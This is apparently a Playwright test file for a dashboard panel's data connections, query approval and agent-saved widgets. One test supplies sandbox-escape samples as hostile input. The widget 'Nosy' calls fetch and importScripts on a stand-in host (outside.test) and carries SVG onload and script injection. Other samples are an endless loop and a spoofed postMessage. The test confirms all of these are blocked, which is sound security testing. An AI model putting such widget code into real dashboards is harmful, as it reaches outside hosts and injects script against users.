import { mkdir, writeFile } from 'node:fs/promises';
import path from 'node:path';
import type { Page, TestInfo } from '@playwright/test';
import { Hono } from 'hono';
import { test, expect } from './fixtures.js';
import { openPlace } from './workspaceMenu.js';

const workspaces = [
  {
    repos: [],
    assistants: [],
    mode: 'in-place',
    createdAt: '2026-12-01T00:00:00.000Z',
    id: 'alpha',
    branchName: 'alpha',
    name: 'Alpha work',
    description: 'Monitoring',
    workspacePath: '/ws/alpha',
  },
];
test.use({ workspacesData: [workspaces, { option: true }], viewport: { width: 1440, height: 900 } });

// Use the built HTTP handlers and real file-backed dashboard. Only the outside service is simulated.
async function openInsights(page: Page, info: TestInfo) {
  const { Dashboards } = await import('../../dist/core/dashboard/index.js');
  const { registerDashboardRoutes } = await import('../../dist/http/dashboard-routes.js');
  const workspace = info.outputPath('workspace');
  await mkdir(workspace, { recursive: true });
  await writeFile(path.join(workspace, 'contextspace.json'), JSON.stringify({ ...workspaces[0], workspacePath: workspace }));
  const calls: string[] = [];
  const dashboards = new Dashboards({
    home: info.outputPath('profile'),
    send: async (request) => {
      calls.push(request.path);
      return {
        status: request.path === '/wrong' ? 404 : 200,
        headers: { 'content-type': 'application/json' },
        text: JSON.stringify({ samples: [{ count: 5 }, { count: 12 }, { count: 7 }, { count: 21 }] }),
      };
    },
  });
  const app = new Hono();
  registerDashboardRoutes(app, async (id) => (id === 'alpha' ? workspace : null), dashboards);
  await page.route(/\/api\/(workspace\/alpha\/)?dashboard(\/|$)/, async (route) => {
    const req = route.request();
    const url = new URL(req.url());
    const response = await app.request(url.pathname + url.search, {
      method: req.method(),
      headers: { 'content-type': 'application/json' },
      body: req.postData() ?? undefined,
    });
    await route.fulfill({ status: response.status, contentType: 'application/json', body: await response.text() });
  });
  await page.goto('/#/workspaces/alpha/chat');
  await openPlace(page, 'Insights');
  const panel = page.getByRole('region', { name: 'Insights' });
  const click = (name: string) => panel.getByRole('button', { name, exact: true }).click();
  return { panel, click, calls, dashboards, workspace };
}

test('a custom source becomes a reusable widget only after query approval', async ({ page }, info) => {
  const { panel, click, calls, dashboards } = await openInsights(page, info);
  await click('Add widget');
  await click('Connect Any web address');
  await panel.getByLabel('Connection name').fill('Storefront');
  await panel.getByLabel('Server address').fill('https://metrics.example.test');
  await panel.getByLabel('Test path').fill('/wrong');
  await click('Test and save');
  await expect(panel.getByRole('alert')).toBeVisible();
  expect(await dashboards.connections()).toHaveLength(0);
  await panel.getByLabel('Test path').fill('/metrics');
  await click('Test and save');
  await panel.getByLabel('Widget title').fill('Order volume');
  await expect(panel.getByLabel('Request path')).toHaveValue('/metrics');
  await panel.getByLabel('Rows path').fill('samples');
  await panel.getByLabel('Column 1 path').fill('count');
  await panel.getByLabel('Display').selectOption('line');
  await panel.getByRole('combobox', { name: 'Value', exact: true }).selectOption('formula');
  await panel.getByRole('textbox', { name: 'Formula', exact: true }).fill('value * 2');
  await click('Run preview');
  await expect(panel.getByRole('slider')).toHaveAttribute('aria-valuetext', /42/);
  await click('Save widget');
  await expect(panel.getByText('/metrics', { exact: true })).toBeVisible();
  expect(calls).toEqual(['/wrong', '/metrics', '/metrics']);
  await click('Allow query');
  const card = panel.getByRole('article', { name: 'Order volume' });
  await expect(card.getByRole('slider')).toHaveAttribute('aria-valuetext', /42/);
  await click('Refresh Order volume');
  await expect.poll(() => calls.length).toBe(5);
  await page.reload();
  await expect(card.getByRole('slider')).toHaveAttribute('aria-valuetext', /42/);
  await click('Manage Order volume');
  await click('Edit widget');
  await panel.getByLabel('Request path').fill('/different');
  await click('Save changes');
  await expect(panel.getByRole('button', { name: 'Allow query' })).toBeVisible();
  expect(calls).not.toContain('/different');
});

test('import a vendor description and connect without changing the app', async ({ page }, info) => {
  const { panel, click, calls, dashboards } = await openInsights(page, info);
  await click('Data connections');
  await click('Import vendor');
  await panel.getByLabel('Vendor description').fill(
    JSON.stringify({
      id: 'inventory',
      name: 'Inventory',
      description: 'Warehouse stock',
      addresses: [{ id: 'eu', label: 'Europe', origin: 'https://warehouse.example.test' }],
      fields: [{ id: 'store', label: 'Store ID' }],
      signIn: { kind: 'none' },
      language: 'path',
      test: '/status',
      starters: [
        {
          id: 'available',
          title: 'Available items',
          description: 'Stock by location',
          query: '/stores/$store',
          everyMinutes: 5,
          shape: { rows: 'samples', columns: { items: 'count' } },
          draw: { kind: 'table' },
        },
      ],
    }),
  );
  await click('Import vendor');
  await click('Connect Inventory');
  await panel.getByLabel('Store ID').fill('north');
  await click('Test and save');
  await expect(panel.getByText('https://warehouse.example.test', { exact: true })).toBeVisible();
  await click('Back');
  await click('Add widget');
  await click('Use connection');
  expect(calls).toEqual(['/status']);
  await click('Add Available items');
  await expect(panel.getByRole('cell', { name: '21' })).toBeVisible();
  expect(calls).toEqual(['/status', '/stores/north']);
  await click('Data connections');
  page.once('dialog', (dialog) => dialog.accept());
  await click('Disconnect');
  await expect(panel.getByRole('button', { name: 'Disconnect' })).toHaveCount(0);
  expect(await dashboards.connections()).toHaveLength(0);
  await click('Back');
  await expect(panel.getByRole('button', { name: 'Review query' })).toBeVisible();
  await expect(panel.getByRole('table')).toHaveCount(0);
});

test('an agent fills the dashboard once the person lets it read', async ({ page }, info) => {
  const { panel, click, dashboards, workspace } = await openInsights(page, info);
  await click('Any web address');
  await panel.getByLabel('Connection name').fill('Storefront');
  await panel.getByLabel('Server address').fill('https://metrics.example.test');
  await expect(panel.getByRole('checkbox', { name: /Agents in this workspace may read/ })).toBeChecked();
  await click('Test and save');
  await expect(panel.getByText('Agents here can read Storefront.')).toBeVisible();
  const [{ id }] = await dashboards.connections();
  const outside: string[] = [];
  page.on('request', (request) => { if (request.url().includes('outside.test')) outside.push(request.url()); });

  // What the agent's tool calls. The open page shows it without a reload.
  const base = { query: '/metrics', everyMinutes: 5, shape: { rows: 'samples', columns: { count: 'count' } } };
  const draw = (code: string) => ({ kind: 'code' as const, code });
  await dashboards.agentSaveWidget(workspace, id, {
    ...base, title: 'Orders drawn freely', about: 'Below 5 is bad.',
    draw: draw('return `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 ${width} ${height}">${rows.map((r, i) => `<rect x="${i * 40}" width="30" height="${r.count * 5}" fill="${colors.accent}"/>`).join("")}</svg>`'),
  });
  const free = panel.getByRole('article', { name: 'Orders drawn freely' });
  await expect(free.getByText('Below 5 is bad.')).toBeVisible();
  const picture = free.getByRole('img', { name: 'Orders drawn freely' });
  await expect.poll(() => picture.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBeGreaterThan(0);

  await expect(free.getByRole('button', { name: 'Discuss in chat' })).toBeVisible();
  await dashboards.agentSaveWidget(workspace, id, { ...base, title: 'Never ends', draw: draw('for (;;) {}') });
  await dashboards.agentSaveWidget(workspace, id, { ...base, title: 'Pretends', draw: draw('postMessage("ready"); return "<svg/>"') });
  await dashboards.agentSaveWidget(workspace, id, {
    ...base, title: 'Nosy',
    draw: draw('fetch("https://outside.test/fetch"); try { importScripts("https://outside.test/import"); } catch {} return `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9" onload="parent.hacked=1"><image href="https://outside.test/image" width="9" height="9"/><script>top.hacked = 1</script></svg>`'),
  });
  await expect(panel.getByRole('article', { name: 'Never ends' }).getByRole('alert')).toContainText('longer than a second');
  await expect(panel.getByRole('article', { name: 'Pretends' }).getByRole('alert')).toContainText('gave nothing back');
  await expect(panel.getByRole('article', { name: 'Nosy' }).getByRole('img')).toBeVisible();
  expect(outside).toEqual([]);
  expect(await page.evaluate(() => 'hacked' in window)).toBe(false);

  await click('Data connections');
  await panel.getByRole('switch', { name: 'Agents here may read Storefront' }).click();
  await click('Back');
  await expect(panel.getByRole('button', { name: 'Review query' })).toHaveCount(4);
  await expect(dashboards.agentQuery(workspace, id, '/metrics', 24)).rejects.toThrow('has not let agents');
});

test('changing columns on an existing agent widget updates the open table for the same query', async ({ page }, info) => {
  const { panel, click, dashboards, workspace } = await openInsights(page, info);
  await click('Any web address');
  await panel.getByLabel('Server address').fill('https://metrics.example.test');
  await panel.getByLabel(/Agents in this workspace may read/).check();
  await click('Test and save');
  await expect(panel.getByText(/Agents here can read/)).toBeVisible();
  const [{ id }] = await dashboards.connections();
  const table = (column: string) => ({
    title: 'Website activity',
    about: 'Daily counts',
    query: '/metrics',
    everyMinutes: 15,
    shape: { rows: 'samples', columns: { [column]: 'count' } },
    draw: { kind: 'table' as const },
  });
  const { widget } = await dashboards.agentSaveWidget(workspace, id, table('events'));
  await expect(panel.getByRole('columnheader', { name: 'events' })).toBeVisible({ timeout: 10000 });
  // The source decides the period, so the page offers no time range until a widget follows it.
  await expect(panel.getByRole('combobox', { name: 'Time range' })).toHaveCount(0);
  const ranged = { ...table('recent'), title: 'Recent activity', query: '/metrics?from=$since' };
  await dashboards.agentSaveWidget(workspace, id, ranged);
  await expect(panel.getByRole('combobox', { name: 'Time range' })).toBeVisible({ timeout: 10000 });
  await expect(panel.getByRole('article', { name: 'Website activity' })).toContainText('Ignores the time range');
  const recent = panel.getByRole('article', { name: 'Recent activity' });
  await expect(recent.getByRole('table')).toBeVisible();
  await expect(recent).not.toContainText('Ignores the time range');
  await dashboards.agentSaveWidget(workspace, id, table('clicks'), widget.id);
  await expect(panel.getByRole('columnheader', { name: 'clicks' })).toBeVisible({ timeout: 10000 });
  await expect(panel.getByRole('columnheader', { name: 'events' })).toHaveCount(0);
  await expect(panel.getByRole('article', { name: 'Website activity' }).getByRole('cell', { name: '21' })).toBeVisible();
});

test('a vendor whose queries might change something is not offered to agents', async ({ page }, info) => {
  const { panel, click, dashboards } = await openInsights(page, info);
  await dashboards.saveVendor({
    id: 'ledger', name: 'Ledger', description: 'Orders', addresses: [{ id: 'main', label: 'Main', origin: 'https://ledger.example.test' }],
    fields: [], signIn: { kind: 'none' }, language: 'text', request: { path: '/query', body: { q: { $: 'query' } } }, test: 'select 1', starters: [],
  });
  await page.reload();
  await click('Data connections');
  await click('Connect Ledger');
  await expect(panel.getByLabel('Connection name')).toBeVisible();
  await expect(panel.getByLabel(/Agents in this workspace may read/)).toHaveCount(0);
  await click('Test and save');
  await expect(panel.getByRole('button', { name: 'Disconnect' })).toBeVisible();
  await expect(panel.getByRole('switch')).toHaveCount(0);
  expect(await dashboards.connections()).toHaveLength(1);
});
